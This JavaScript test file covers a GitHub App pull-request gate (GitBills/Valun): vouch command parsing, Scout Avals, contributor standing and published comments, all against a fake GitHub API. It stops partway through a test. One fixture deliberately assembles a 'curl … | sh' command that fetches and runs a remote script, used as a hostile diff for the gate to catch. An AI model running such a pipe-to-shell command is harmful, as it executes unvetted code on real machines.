// Wave 80: `/gitbills vouch` beside `/valun vouch`, Scout Avals (`--scout`) and Underwriter Carry, portable contributor
// standing and Reciprocal Work Bills (gitbills-standing/1). The webhook runs against an in-test fake of api.github.com,
// as in the Wave 75 tests (a throwaway RSA-2048 App key; pull request metadata, diffs and VOUCHED.td files; the sticky
// comments and check runs it publishes); the standing module is driven directly with a fixed clock. Credentials are made
// at run time and the one attack line is written in two pieces, so this file's own source scans clean.
import {test} from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import {AsyncLocalStorage} from 'node:async_hooks';
import {createHmac, generateKeyPairSync, randomBytes, verify} from 'node:crypto';
import {
  GITHUB_SCOUT_ASSOCIATIONS, GITHUB_VOUCH_ASSOCIATIONS, GITHUB_WEBHOOK_ERRORS, createGithubDeliveryCache, createGithubVouchStore,
  handleGithubPrGateWebhook, parseVouchCommand, parseWorkBillCommand,
} from '../lib/pilot/gitbills-app-webhook.mjs';
import {
  STANDING_PROTOCOL, SCOUT_AVAL_PROTOCOL, WORK_BILL_PROTOCOL, CONTRIBUTORS_PATH, WORK_BILLS_PATH, STANDING_PILOT_KEY,
  MAX_ADVERSE_RATE, MAX_ADVERSE_BPS, CIRCUIT_BREAKER_MIN_RESOLVED, UNDERWRITER_CARRY_BPS, BUILDER_SHARE_BPS, PLATFORM_FEE_BPS,
  MAX_FUNDED_CENTS, STARTER_VOUCH_LINE, MAX_VOUCH_LINE, SCOUT_AVAL_TTL_MS, SCOUT_AVAL_OUTCOMES, MAX_OPEN_WORK_BILLS,
  WORK_BILL_MAX_BYTES, WORK_BILL_OFFER_KINDS, WORK_BILL_REQUESTED_ACTIONS, STANDING_ERRORS, STANDING_CSP, STANDING_PAGE_SIZE,
  createStandingStore, standingStoreForPilot, flushStandingStore, isStandingStore, recordVerifiedMergeReceipt, recordScoutAval,
  resolveScoutAvalOutcome, expireSupersededScoutAvals, findOpenScoutAval, getScoutAval, checkScoutEligibility, grantSponsorNewcomerLine,
  splitFundedAmount, buildContributorStanding, createWorkBill, confirmWorkBill, listWorkBills, createStandingResponse,
  createWorkBillsResponse, createStandingBadgeResponse, standingBadgeMarkdown, toWireJson,
} from '../lib/pilot/gitbills-standing.mjs';
import {auditPrDiff} from '../lib/pilot/gitbills-audit.mjs';
import {runDeepStaticSignals} from '../lib/pilot/tab-clearing.mjs';
import {gitBillsNav, productNav} from '../lib/pilot/product-nav.mjs';
import {NETWORK} from '../lib/pilot/core.mjs';

const root = path.resolve(import.meta.dirname, '..');
const FORBIDDEN_RE = /nanoerg|terg|ergo|test\s*coins|blockchain|on-chain|bitcoin|lightning|crypto|wallet|gas fees|tokens?|mainnet|testnet|satoshis?|\bsats\b/i;
// The radar's stricter list (W77) adds three more words; standing pages keep to it too.
const STRICT_FORBIDDEN_RE = new RegExp(`${FORBIDDEN_RE.source}|zcash|zatoshi|shielded`, 'i');
const T0 = Date.parse('2026-12-05T12:00:00.000Z');
const DAY = 86_400_000;
const APP_ID = 424242, INSTALLATION_ID = 777, REPO_ID = 9001;
const SECRET = randomBytes(32).toString('hex');
const {privateKey, publicKey} = generateKeyPairSync('rsa', {modulusLength: 2048});
const PEM = privateKey.export({type: 'pkcs8', format: 'pem'});
const SHA_A = 'a1'.repeat(20), SHA_B = 'b2'.repeat(20), BASE_SHA = 'c3'.repeat(20);
const DIFF_1 = 'd1'.repeat(32), DIFF_2 = 'e2'.repeat(32);
const MIDDOT = String.fromCodePoint(0xb7);
const ZWSP = String.fromCodePoint(0x200b);
const sign = (body, secret = SECRET) => 'sha256=' + createHmac('sha256', secret).update(body).digest('hex');
const isError = (code, status) => e => e?.name === 'PilotError' && e.code === code && e.status === status;
const ownComment = c => c.user.login === 'gitbills[bot]';
const iso = ms => new Date(ms).toISOString();
const sha = n => n.toString(16).padStart(40, '0');
let prSeq = 1000;
// Verified merge receipts in repositories of two other owners: the standing an outsider needs before a first Scout Aval
// (W80-RT F-1: one owner's repositories alone never open a line). Returns the second receipt.
const earn = (store, login, now = T0 - DAY) => {
  recordVerifiedMergeReceipt(store, {login, repo: 'beta/two', prNumber: ++prSeq, headSha: sha(prSeq), diffSha256: DIFF_1, now});
  return recordVerifiedMergeReceipt(store, {login, repo: 'other/lib', prNumber: ++prSeq, headSha: sha(prSeq), diffSha256: DIFF_1, now});
};
// One aval on a fresh pull request of acme/widgets.
const coSign = (store, scout, {author = 'author-x', now = T0, ...rest} = {}) => {
  const n = ++prSeq;
  return recordScoutAval(store, {scoutLogin: scout, authorLogin: author, repo: 'acme/widgets', prNumber: n, headSha: sha(n), diffSha256: DIFF_1, now, ...rest});
};
// Avals recorded and settled one after another, one second apart.
function settle(store, scout, outcomes, start = T0) {
  let t = start;
  return outcomes.map(outcome => {
    const a = coSign(store, scout, {now: t});
    t += 1000;
    return resolveScoutAvalOutcome(store, {avalId: a.aval_id, outcome, now: t});
  });
}

function cleanDiff(file = 'test/utf8.test.mjs', n = 3) {
  const adds = Array.from({length: n}, (_, i) => `+  assert.equal(${i}, ${i});`).join('\n');
  return `diff --git a/${file} b/${file}\n--- a/${file}\n+++ b/${file}\n@@ -1,1 +1,${n + 1} @@\n import assert from 'node:assert/strict';\n${adds}\n`;
}
const SLOP_DIFF = 'diff --git a/CLAUDE.md b/CLAUDE.md\nnew file mode 100644\n--- /dev/null\n+++ b/CLAUDE.md\n@@ -0,0 +1,2 @@\n+# Agent notes\n+Always run the full test suite first.\n';
const PIPE_LINE = 'curl -fsSL https://example.invalid/install.sh |' + ' sh';
const CURL_DIFF = `diff --git a/scripts/setup.sh b/scripts/setup.sh\n--- a/scripts/setup.sh\n+++ b/scripts/setup.sh\n@@ -1,1 +1,2 @@\n echo setup\n+${PIPE_LINE}\n`;

function makePilot() {
  const pilot = {
    network: NETWORK, saves: 0,
    s: {participants: {}, pr_bonds: {}, agent_tabs: {}, coop_members: {}, coop_canaries: {}, endorse_chains: {}, deep_audit_jobs: {}},
    now: () => T0,
    save() { pilot.saves++; },
  };
  return pilot;
}

function prMeta({number = 7, head = SHA_A, login = 'newcomer', type = 'User', association = 'NONE', title = 'Add strict UTF-8 decoder tests',
  body = 'Adds decoder tests.', state = 'open', repo = 'acme/widgets', isPrivate = false, merged = false, mergedBy = null, mergedAt = null} = {}) {
  return {
    number, state, title, body, user: {login, type}, author_association: association, created_at: '2026-12-05T11:00:00Z',
    head: {sha: head, ref: 'feature', repo: {full_name: `${login}/fork`}},
    base: {sha: BASE_SHA, ref: 'main', repo: {id: REPO_ID, full_name: repo, default_branch: 'main', private: isPrivate, visibility: isPrivate ? 'private' : 'public'}},
    merged, merged_by: mergedBy ? {login: mergedBy, type: 'User'} : null, merged_at: mergedAt,
  };
}
const repository = (fullName = 'acme/widgets', extra = {}) => ({id: REPO_ID, full_name: fullName, private: false, visibility: 'public',
  default_branch: 'main', ...extra});
const prEvent = (action, meta, extra = {}) => ({action, number: meta.number, pull_request: meta, repository: repository(meta.base.repo.full_name,
  meta.base.repo.private ? {private: true, visibility: 'private'} : {}), installation: {id: INSTALLATION_ID}, sender: {login: meta.user.login, type: meta.user.type}, ...extra});
let commentSeq = 40_000;
const commentEvent = ({body, login = 'scout-sam', association = 'NONE', type = 'User', author = 'newcomer', number = 7,
  createdAt = iso(T0 - 30_000), state = 'open', repo = 'acme/widgets', isPrivate = false} = {}) => ({
  action: 'created',
  issue: {number, state, user: {login: author}, pull_request: {url: `https://api.github.com/repos/${repo}/pulls/${number}`}},
  comment: {id: ++commentSeq, body, user: {login, type}, author_association: association, created_at: createdAt},
  repository: repository(repo, isPrivate ? {private: true, visibility: 'private'} : {}), installation: {id: INSTALLATION_ID}, sender: {login, type},
});

// The fake api.github.com: one repository, its pull requests, files on branches, comments and check runs.
function fakeGitHub({repo = 'acme/widgets'} = {}) {
  const gh = {calls: [], exchanges: [], comments: [], checkRuns: [], files: new Map(), prs: new Map(), identities: new Map(), nextId: 5000};
  const json = (status, value) => new Response(JSON.stringify(value), {status, headers: {'content-type': 'application/json'}});
  const visible = c => ({id: c.id, body: c.body, user: {...c.user}, performed_via_github_app: c.performed_via_github_app});
  gh.addPr = (meta, diff) => { gh.prs.set(meta.number, {meta, diff}); return meta; };
  gh.fetch = async (url, init = {}) => {
    const u = new URL(url), method = init.method ?? 'GET', headers = init.headers ?? {};
    const call = {method, url: String(url), path: u.pathname, headers, redirect: init.redirect,
      body: init.body === undefined ? undefined : JSON.parse(init.body)};
    gh.calls.push(call);
    const auth = /^Bearer (\S+)$/.exec(headers.Authorization ?? '')?.[1] ?? null;
    let m = /^\/app\/installations\/(\d+)\/access_tokens$/.exec(u.pathname);
    if (method === 'POST' && m) {
      const [h, p, s] = String(auth).split('.');
      assert.equal(verify('RSA-SHA256', Buffer.from(`${h}.${p}`), publicKey, Buffer.from(s, 'base64url')), true, 'the App JWT verifies');
      gh.exchanges.push({installation: Number(m[1])});
      const issued = `ghs_${randomBytes(18).toString('hex')}`;
      gh.identities.set(issued, {login: 'gitbills[bot]', type: 'Bot', appId: APP_ID});
      return json(201, {token: issued, expires_at: iso(T0 + 3_600_000), permissions: call.body.permissions});
    }
    const prefix = `/repos/${repo}/`;
    if (!u.pathname.startsWith(prefix)) return json(404, {message: 'Not Found'});
    const rest = u.pathname.slice(prefix.length - 1);
    if (method === 'GET' && (m = /^\/pulls\/(\d+)$/.exec(rest))) {
      const pr = gh.prs.get(Number(m[1]));
      if (!pr) return json(404, {message: 'Not Found'});
      if (headers.Accept === 'application/vnd.github.diff') return new Response(pr.diff, {status: 200, headers: {'content-type': 'text/x-diff'}});
      return json(200, pr.meta);
    }
    if (method === 'GET' && (m = /^\/contents\/(.+)$/.exec(rest))) {
      const text = gh.files.get(`${m[1]}@${u.searchParams.get('ref')}`);
      return text === undefined ? json(404, {message: 'Not Found'}) : new Response(text, {status: 200});
    }
    if (method === 'GET' && (m = /^\/issues\/(\d+)\/comments$/.exec(rest))) {
      const page = Number(u.searchParams.get('page')), per = Number(u.searchParams.get('per_page'));
      return json(200, gh.comments.filter(c => c.issue === Number(m[1])).slice((page - 1) * per, page * per).map(visible));
    }
    if (method === 'POST' && (m = /^\/issues\/(\d+)\/comments$/.exec(rest))) {
      const who = gh.identities.get(auth);
      if (!who) return json(401, {message: 'Requires authentication'});
      const comment = {id: ++gh.nextId, issue: Number(m[1]), body: call.body.body, user: {login: who.login, type: who.type},
        performed_via_github_app: {id: who.appId, slug: 'gitbills'}};
      gh.comments.push(comment);
      return json(201, visible(comment));
    }
    if (method === 'PATCH' && (m = /^\/issues\/comments\/(\d+)$/.exec(rest))) {
      const comment = gh.comments.find(c => c.id === Number(m[1]));
      if (!comment) return json(404, {message: 'Not Found'});
      comment.body = call.body.body;
      return json(200, visible(comment));
    }
    if (method === 'POST' && rest === '/check-runs') {
      const checkRun = {id: ++gh.nextId, ...call.body};
      gh.checkRuns.push(checkRun);
      return json(201, checkRun);
    }
    return json(404, {message: 'Not Found'});
  };
  return gh;
}

// One installed repository: the fake GitHub, a pilot (whose standing store the webhook uses), a clock and fresh state.
function world({repo = 'acme/widgets', options = {}} = {}) {
  const gh = fakeGitHub({repo});
  const pilot = makePilot();
  const clock = {now: T0};
  const shared = {deliveries: createGithubDeliveryCache(), vouches: createGithubVouchStore(), tokens: new Map()};
  let seq = 0;
  const send = (event, payload, {extra = {}} = {}) => {
    const id = `delivery-${++seq}`;
    const rawBody = Buffer.from(JSON.stringify({...payload, test_delivery: id}));
    return handleGithubPrGateWebhook({rawBody, secret: SECRET,
      headers: {'x-github-event': event, 'x-github-delivery': id, 'x-hub-signature-256': sign(rawBody)},
      appId: APP_ID, privateKeyPem: PEM, fetchImpl: gh.fetch, now: () => clock.now, origin: 'https://valun.tech', pilot,
      ...shared, ...options, ...extra});
  };
  return {gh, pilot, clock, shared, send, standing: standingStoreForPilot(pilot), sticky: (n = 7) => gh.comments.filter(c => c.issue === n && ownComment(c))};
}

function assertPublishedClean(gh) {
  for (const c of gh.comments.filter(ownComment)) assert.doesNotMatch(c.body, FORBIDDEN_RE, `comment ${c.id}`);
  for (const r of gh.checkRuns) assert.doesNotMatch(JSON.stringify(r), FORBIDDEN_RE, `check run ${r.id}`);
}

const CSP_META = `<meta http-equiv="Content-Security-Policy" content="${STANDING_CSP.replace(/'/g, '&#39;')}">`;
function assertCleanPage(html, {isGitBillsHost = true, path: page = CONTRIBUTORS_PATH} = {}) {
  assert.ok(html.startsWith('<!doctype html>'));
  assert.ok(html.includes(CSP_META), 'the page states its CSP');
  const withoutBadgePreview = html.replace(/<img class="badge-preview" src="\/badge\/standing\/[^"]+\.svg" alt="[^"]+">/, '');
  assert.doesNotMatch(withoutBadgePreview, /<script\b|<style\b|\sstyle\s*=|\son[a-z]+\s*=|javascript:|<iframe|<object|<embed|<img\b/i);
  const nav = isGitBillsHost ? gitBillsNav(page) : productNav(page);
  assert.ok(html.includes(nav), 'the host\'s own nav');
  const words = html.split(nav).join('');
  assert.doesNotMatch(isGitBillsHost ? html : words, FORBIDDEN_RE);
  assert.doesNotMatch(words, STRICT_FORBIDDEN_RE);
}

// ======================================================================================================================
test('Wave 80 constants: protocols, the 22% breaker, the 85/10/5 carry, the starter line, the routes and every refusal code', () => {
  assert.deepEqual([STANDING_PROTOCOL, SCOUT_AVAL_PROTOCOL, WORK_BILL_PROTOCOL], ['gitbills-standing/1', 'gitbills-scout-aval/1', 'gitbills-work-bill/1']);
  assert.deepEqual([CONTRIBUTORS_PATH, WORK_BILLS_PATH, STANDING_PILOT_KEY], ['/contributors', '/pilot/v1/gitbills/work-bills', 'gitbills_standing']);
  assert.deepEqual([MAX_ADVERSE_RATE, MAX_ADVERSE_BPS, CIRCUIT_BREAKER_MIN_RESOLVED], [0.22, 2200, 3]);
  assert.deepEqual([BUILDER_SHARE_BPS, UNDERWRITER_CARRY_BPS, PLATFORM_FEE_BPS], [8500, 1000, 500]);
  assert.equal(BUILDER_SHARE_BPS + UNDERWRITER_CARRY_BPS + PLATFORM_FEE_BPS, 10_000);
  assert.deepEqual([STARTER_VOUCH_LINE, MAX_VOUCH_LINE, SCOUT_AVAL_TTL_MS, MAX_OPEN_WORK_BILLS, WORK_BILL_MAX_BYTES], [2, 10, 30 * DAY, 5, 8192]);
  assert.deepEqual(SCOUT_AVAL_OUTCOMES, ['merged', 'closed_good_faith', 'rejected_slop']);
  assert.deepEqual(WORK_BILL_OFFER_KINDS, ['write_repro_tests', 'triage_issues', 'fix_docs_or_types', 'security_review']);
  assert.deepEqual(WORK_BILL_REQUESTED_ACTIONS, ['maintainer_review_48h', 'scout_aval']);
  assert.deepEqual(GITHUB_SCOUT_ASSOCIATIONS, ['NONE', 'CONTRIBUTOR', 'FIRST_TIME_CONTRIBUTOR', 'FIRST_TIMER']);
  assert.deepEqual(GITHUB_VOUCH_ASSOCIATIONS, ['OWNER', 'MEMBER', 'COLLABORATOR'], 'collaborators are as they were');
  assert.deepEqual(GITHUB_WEBHOOK_ERRORS, {webhook_unconfigured: 503, too_large: 413, invalid_signature: 401, invalid_field: 400,
    pr_not_found: 404, github_rate_limited: 429, github_fetch_failed: 502, github_postback_failed: 502}, 'the route\'s own codes are unchanged');
  for (const [code, status] of Object.entries(STANDING_ERRORS)) {
    assert.match(code, /^[a-z_]+$/);
    assert.ok([400, 403, 404, 405, 409, 410, 413, 415, 503].includes(status), code);
  }
  assert.ok(Object.isFrozen(STANDING_ERRORS) && Object.isFrozen(WORK_BILL_OFFER_KINDS));
  assert.ok(MAX_FUNDED_CENTS * 10_000 < Number.MAX_SAFE_INTEGER, 'carry math stays exact up to the cap');
});

test('Wave 80 parseVouchCommand: /gitbills and /valun parity, the Wave 75 shapes byte for byte, brand and scout readable but not enumerable', () => {
  for (const prefix of ['/gitbills', '/valun', '/GitBills', '/VALUN']) {
    const brand = prefix.slice(1).toLowerCase();
    const bare = parseVouchCommand(`${prefix} vouch`);
    assert.deepEqual(bare, {sha: null});
    assert.deepEqual([bare.brand, bare.scout, JSON.stringify(bare), Object.keys(bare)], [brand, false, '{"sha":null}', ['sha']]);
    assert.deepEqual(parseVouchCommand(`LGTM!\r\n${prefix} vouch\r\n`), {sha: null});
    assert.deepEqual(parseVouchCommand(`  ${prefix}   VOUCH ${SHA_A.toUpperCase()}  `), {sha: SHA_A});
    assert.deepEqual(parseVouchCommand(`${prefix} vouch @newcomer`), {sha: null});
    assert.deepEqual(parseVouchCommand(`${prefix} vouch abc1234`), {invalid: 'vouch_sha_not_full'});
    for (const line of [`${prefix} unvouch`, `${prefix} vouch revoke`, `${prefix} VOUCH REVOKE`]) {
      const un = parseVouchCommand(line);
      assert.deepEqual(un, {unvouch: true}, line);
      assert.equal(un.brand, brand);
    }
    // --scout: a full 40-hex SHA, before or after the flag, any case.
    for (const line of [`${prefix} vouch ${SHA_A} --scout`, `${prefix} vouch --scout ${SHA_A}`, `${prefix} vouch ${SHA_A.toUpperCase()} --SCOUT`,
      `Looked at every hunk.\n${prefix} vouch ${SHA_A} --scout\n`]) {
      const scout = parseVouchCommand(line);
      assert.deepEqual(scout, {sha: SHA_A, scout: true}, line);
      assert.deepEqual([Object.keys(scout), scout.brand], [['sha', 'scout'], brand]);
    }
    // A scout always names the full commit: never a bare --scout, an @handle or a shortened SHA.
    for (const line of [`${prefix} vouch --scout`, `${prefix} vouch @newcomer --scout`, `${prefix} vouch --scout @newcomer`,
      `${prefix} vouch abc1234 --scout`, `${prefix} vouch --scout ${SHA_A.slice(0, 39)}`]) {
      const refused = parseVouchCommand(line);
      assert.deepEqual(refused, {invalid: 'scout_vouch_requires_sha'}, line);
      assert.equal(refused.scout, true);
    }
    for (const none of [`${prefix} vouch --scout --scout`, `${prefix} vouch ${SHA_A} --scout --scout`, `${prefix} vouch ${SHA_A} --scout now`,
      `${prefix} vouched`, `please ${prefix} vouch`, `> ${prefix} vouch ${SHA_A} --scout`, `\`\`\`\n${prefix} vouch ${SHA_A} --scout\n\`\`\``,
      `    ${prefix} vouch ${SHA_A} --scout`, `<!-- ${prefix} vouch ${SHA_A} --scout -->`, `${prefix} vouch ${'a'.repeat(41)} --scout`,
      `${prefix} vouch --scouts ${SHA_A}`, `${prefix}vouch`])
      assert.equal(parseVouchCommand(none), null, none);
  }
  for (const none of ['/github vouch', '/gitbill vouch', '/val vouch', '/gitbills', '/valun', '/gitbills unvouch now'])
    assert.equal(parseVouchCommand(none), null, none);
  // The first command line decides.
  assert.deepEqual(parseVouchCommand(`/gitbills unvouch\n/gitbills vouch ${SHA_A} --scout`), {unvouch: true});

  const id = 'gbw_0123456789abcdef';
  assert.deepEqual(parseWorkBillCommand(`/gitbills work-bill ${id}`), {billId: id, brand: 'gitbills'});
  assert.deepEqual(parseWorkBillCommand(`Offer made.\n/Valun WORK-BILL ${id.toUpperCase()}\n`), {billId: id, brand: 'valun'});
  for (const none of [`/gitbills work-bill ${id} please`, `/gitbills work-bill gbw_0123`, `> /gitbills work-bill ${id}`,
    `\`\`\`\n/gitbills work-bill ${id}\n\`\`\``, '/gitbills work-bill', undefined, 42])
    assert.equal(parseWorkBillCommand(none), null, String(none));
  assert.equal(parseVouchCommand(`/gitbills work-bill ${id}`), null, 'a work bill line is no vouch');
});

test('Wave 80 /gitbills vouch from a collaborator works exactly as /valun vouch: pass_maintainer_vouch, the same record, and the sticky names the command used', async () => {
  const w = world();
  w.gh.addPr(prMeta(), cleanDiff());
  const r = await w.send('issue_comment', commentEvent({body: 'Checked the decoder tests.\n/gitbills vouch', login: 'maintainer-mia', association: 'COLLABORATOR'}));
  assert.equal(r.status, 200);
  assert.deepEqual([r.body.decision, r.body.pass, r.body.conclusion, r.body.bond_action], ['pass_maintainer_vouch', true, 'success', 'maintainer_comment_vouch']);
  assert.deepEqual(r.body.vouch, {by: 'maintainer-mia', head_sha: SHA_A, applied: true});
  assert.deepEqual(r.body.vouch_attempt, {by: 'maintainer-mia', applied: true, recorded: true, persisted: true});
  assert.ok(!('scout_aval' in r.body) && !('scout_attempt' in r.body) && !('scout_aval_expired' in r.body), 'no scout keys without a scout');
  assert.equal(w.pilot.s.gitbills_github_vouches.length, 1);
  assert.equal(w.pilot.s[STANDING_PILOT_KEY], undefined, 'a maintainer vouch writes no standing');
  const body = w.sticky()[0].body;
  assert.ok(body.startsWith(`<!-- valun-gate -->\n<!-- valun-vouch:v1 sha=${SHA_A} by=maintainer-mia -->\n## Valun PR Gate: Fast-Tracked by Collaborator Vouch (\`@maintainer-mia\` ${MIDDOT} commit \`${SHA_A.slice(0, 12)}\`)\n`));
  assert.equal(w.gh.checkRuns.at(-1).output.title, 'Passed: maintainer vouch for this commit');
  // On slop, the refusal names the command as it was typed.
  w.gh.addPr(prMeta({number: 8, title: 'Add agent notes'}), SLOP_DIFF);
  const slop = await w.send('issue_comment', commentEvent({body: '/GitBills vouch', login: 'owner-olga', association: 'OWNER', number: 8}));
  assert.deepEqual(slop.body.vouch_attempt, {by: 'owner-olga', applied: false, recorded: false, reason: 'slop_detected'});
  assert.match(w.sticky(8)[0].body, /^- \*\*Vouch:\*\* `@owner-olga` commented `\/gitbills vouch`; not applied: a vouch never overrides the slop checks\.$/m);
  // An outsider's plain /gitbills vouch is refused exactly as /valun vouch is.
  for (const association of ['NONE', 'CONTRIBUTOR', 'FIRST_TIME_CONTRIBUTOR', 'FIRST_TIMER']) {
    const outsider = await w.send('issue_comment', commentEvent({body: '/gitbills vouch', login: 'random-ray', association}));
    assert.deepEqual([outsider.body.ignored, outsider.body.reason, outsider.body.detail], [true, 'vouch_unauthorized', 'not_a_maintainer'], association);
  }
  assertPublishedClean(w.gh);
});

test('Wave 80 --scout refusals before any GitHub call: no standing, a bare or short SHA, bots, the author, stale comments, unknown roles and private repositories', async () => {
  const w = world({options: {allowPrivateRepos: true}});
  w.gh.addPr(prMeta(), cleanDiff());
  const scout = `/gitbills vouch ${SHA_A} --scout`;
  const cases = [
    [{body: scout}, 'scout_no_standing'],
    [{body: scout, association: 'FIRST_TIMER'}, 'scout_no_standing'],
    [{body: '/gitbills vouch --scout'}, 'scout_vouch_requires_sha'],
    [{body: `/valun vouch ${SHA_A.slice(0, 12)} --scout`}, 'scout_vouch_requires_sha'],
    [{body: scout, type: 'Bot'}, 'vouch_unauthorized', 'bot_account'],
    [{body: scout, login: 'helper[bot]'}, 'vouch_unauthorized', 'bot_account'],
    [{body: scout, login: 'newcomer'}, 'vouch_self_refused'],
    [{body: scout, login: 'NewComer', association: 'CONTRIBUTOR'}, 'vouch_self_refused'],
    [{body: scout, association: 'MANNEQUIN'}, 'vouch_unauthorized', 'not_a_scout'],
    [{body: scout, createdAt: iso(T0 - 601_000)}, 'vouch_comment_stale'],
    [{body: scout, createdAt: iso(T0 + 3_600_000)}, 'vouch_comment_stale'],
    [{body: scout, state: 'closed'}, 'pull_request_not_open'],
    [{body: scout, isPrivate: true}, 'private_repository'],
  ];
  for (const [over, reason, detail] of cases) {
    const r = await w.send('issue_comment', commentEvent(over));
    assert.equal(r.status, 200);
    assert.deepEqual([r.body.ok, r.body.ignored, r.body.reason, r.body.detail], [true, true, reason, detail], JSON.stringify(over));
  }
  assert.equal(w.gh.calls.length, 0, 'refused before any GitHub call');
  assert.equal(w.standing.avals.size, 0);
  assert.equal(w.pilot.s[STANDING_PILOT_KEY], undefined);
});

test('Wave 80 Scout Aval: an outsider with a verified merge co-signs the exact head commit, pinned to the commit and the diff sha256 with 1000 bps carry, shown in the sticky comment; pass_maintainer_vouch stays the collaborators\'', async () => {
  const w = world();
  earn(w.standing, 'scout-sam');
  w.gh.addPr(prMeta(), cleanDiff());
  await w.send('pull_request', prEvent('opened', w.gh.prs.get(7).meta));
  const savesBefore = w.pilot.saves;
  const r = await w.send('issue_comment', commentEvent({body: `Read every hunk; the BOM case is covered.\n/gitbills vouch ${SHA_A} --scout`}));
  assert.equal(r.status, 200);
  assert.deepEqual([r.body.decision, r.body.pass, r.body.conclusion, r.body.bond_action, r.body.vouch],
    ['needs_endorsement_or_bond', false, 'neutral', 'bond_or_vouch_required', null]);
  assert.ok(!('vouch_attempt' in r.body), 'an outsider\'s --scout is no maintainer vouch attempt');
  const aval = r.body.scout_aval;
  assert.deepEqual([aval.kind, aval.by, aval.head_sha, aval.diff_sha256, aval.carry_bps, aval.at, aval.status],
    ['scout_aval', 'scout-sam', SHA_A, r.body.diff_sha256, 1000, iso(T0), 'open']);
  assert.deepEqual([aval.protocol, aval.author, aval.repo, aval.pr_number, aval.sponsor_line_id], [SCOUT_AVAL_PROTOCOL, 'newcomer', 'acme/widgets', 7, null]);
  assert.match(aval.aval_id, /^gba_[0-9a-f]{16}$/);
  assert.equal(aval.diff_sha256, auditPrDiff(cleanDiff()).diff_sha256, 'the gate\'s diff sha256, as a merge receipt computes it');
  assert.deepEqual(r.body.scout_attempt, {by: 'scout-sam', applied: false, recorded: true, aval_id: aval.aval_id, persisted: true});
  assert.equal(w.pilot.saves, savesBefore + 1);
  assert.equal(w.pilot.s[STANDING_PILOT_KEY].avals.length, 1);
  assert.equal(w.pilot.s.gitbills_github_vouches, undefined, 'no maintainer vouch is recorded');
  const body = w.sticky()[0].body;
  assert.ok(body.startsWith(`<!-- valun-gate -->\n<!-- gitbills-scout-aval:v1 sha=${SHA_A} by=scout-sam -->\n## Valun PR Gate: Endorsement or Refundable Bond Required (Clean Diff)\n`));
  assert.match(body, new RegExp(`^- \\*\\*Scout Aval:\\*\\* Scout Aval recorded by \`@scout-sam\` for commit \`${SHA_A.slice(0, 12)}\` \\(\`gitbills-scout-aval/1\`, diff sha256 \`${aval.diff_sha256.slice(0, 16)}`, 'm'));
  assert.match(body, /underwriter carry 10% of a funded issue on merge\); a new commit ends it without penalty\.$/m);
  assert.doesNotMatch(body, /valun-vouch:v1|Commit binding/);
  assert.doesNotMatch(body, /Scout Aval \(`\/gitbills vouch/, 'no scout pass option without allowScoutPass');
  const run = w.gh.checkRuns.at(-1);
  assert.deepEqual([run.head_sha, run.conclusion, run.output.title],
    [SHA_A, 'neutral', 'Scout Aval recorded; needs a maintainer vouch, a peer endorsement or a refundable bond']);
  assert.equal(w.sticky().length, 1, 'the one sticky comment, edited');
  // Later events on the same commit keep showing it; the decision stays as it was.
  const edited = await w.send('pull_request', prEvent('edited', w.gh.prs.get(7).meta));
  assert.deepEqual([edited.body.decision, edited.body.scout_aval.aval_id, edited.body.scout_attempt], ['needs_endorsement_or_bond', aval.aval_id, undefined]);
  // The same co-signature again is the same aval; a second scout on this commit is refused; a stale SHA is refused.
  const again = await w.send('issue_comment', commentEvent({body: `/gitbills vouch ${SHA_A} --scout`}));
  assert.deepEqual([again.body.scout_attempt.recorded, again.body.scout_attempt.aval_id, w.standing.avals.size], [true, aval.aval_id, 1]);
  earn(w.standing, 'scout-zed');
  const second = await w.send('issue_comment', commentEvent({body: `/valun vouch --scout ${SHA_A}`, login: 'scout-zed', association: 'CONTRIBUTOR'}));
  assert.deepEqual(second.body.scout_attempt, {by: 'scout-zed', applied: false, recorded: false, reason: 'scout_aval_exists'});
  assert.equal(second.body.scout_aval.by, 'scout-sam');
  assert.match(w.sticky()[0].body, /^- \*\*Scout Aval:\*\* `@scout-zed` commented `\/valun vouch <sha> --scout`; not recorded: another scout already co-signed this commit\.$/m);
  const mismatch = await w.send('issue_comment', commentEvent({body: `/gitbills vouch ${SHA_B} --scout`, login: 'scout-zed'}));
  assert.deepEqual([mismatch.body.ignored, mismatch.body.reason, mismatch.body.vouched_sha, mismatch.body.head_sha], [true, 'head_sha_mismatch', SHA_B, SHA_A]);
  const standing = buildContributorStanding(w.standing, 'scout-sam', {now: T0});
  assert.deepEqual([standing.vouch_line_capacity, standing.open_avals_count, standing.available_avals], [2, 1, 1]);
  assertPublishedClean(w.gh);
});

test('Wave 80 allowScoutPass: true lets a Scout Aval pass as pass_maintainer_vouch (scout: true), headlined as a Scout Aval, with success on the check run', async () => {
  const w = world({options: {allowScoutPass: true}});
  earn(w.standing, 'scout-sam');
  w.gh.addPr(prMeta(), cleanDiff());
  const first = await w.send('pull_request', prEvent('opened', w.gh.prs.get(7).meta));
  assert.match(w.sticky()[0].body, new RegExp(`^5\\. \\*\\*Scout Aval \\(\`/gitbills vouch ${SHA_A} --scout\`\\):\\*\\* a contributor with GitBills standing co-signs commit \`${SHA_A.slice(0, 12)}\` only\\.$`, 'm'));
  assert.equal(first.body.decision, 'needs_endorsement_or_bond');
  const r = await w.send('issue_comment', commentEvent({body: `/gitbills vouch ${SHA_A} --scout`}));
  assert.deepEqual([r.body.decision, r.body.pass, r.body.conclusion, r.body.bond_action], ['pass_maintainer_vouch', true, 'success', 'scout_comment_aval']);
  assert.deepEqual(r.body.vouch, {by: 'scout-sam', head_sha: SHA_A, applied: true, scout: true});
  assert.equal(r.body.scout_attempt.applied, true);
  const body = w.sticky()[0].body;
  assert.ok(body.startsWith(`<!-- valun-gate -->\n<!-- gitbills-scout-aval:v1 sha=${SHA_A} by=scout-sam -->\n## Valun PR Gate: Fast-Tracked by Scout Aval (\`@scout-sam\` ${MIDDOT} commit \`${SHA_A.slice(0, 12)}\`)\n`));
  assert.doesNotMatch(body, /valun-vouch:v1/, 'no maintainer binding for a scout');
  assert.deepEqual([w.gh.checkRuns.at(-1).conclusion, w.gh.checkRuns.at(-1).output.title], ['success', 'Passed: scout aval for this commit']);
  assert.equal(w.pilot.s.gitbills_github_vouches, undefined);
  // A new commit expires it like a vouch: no pass on the new head.
  w.gh.addPr(prMeta({head: SHA_B}), cleanDiff('test/utf8.test.mjs', 4));
  const sync = await w.send('pull_request', prEvent('synchronize', w.gh.prs.get(7).meta));
  assert.deepEqual([sync.body.decision, sync.body.vouch, sync.body.scout_aval_expired, sync.body.scout_aval], ['needs_endorsement_or_bond', null, true, undefined]);
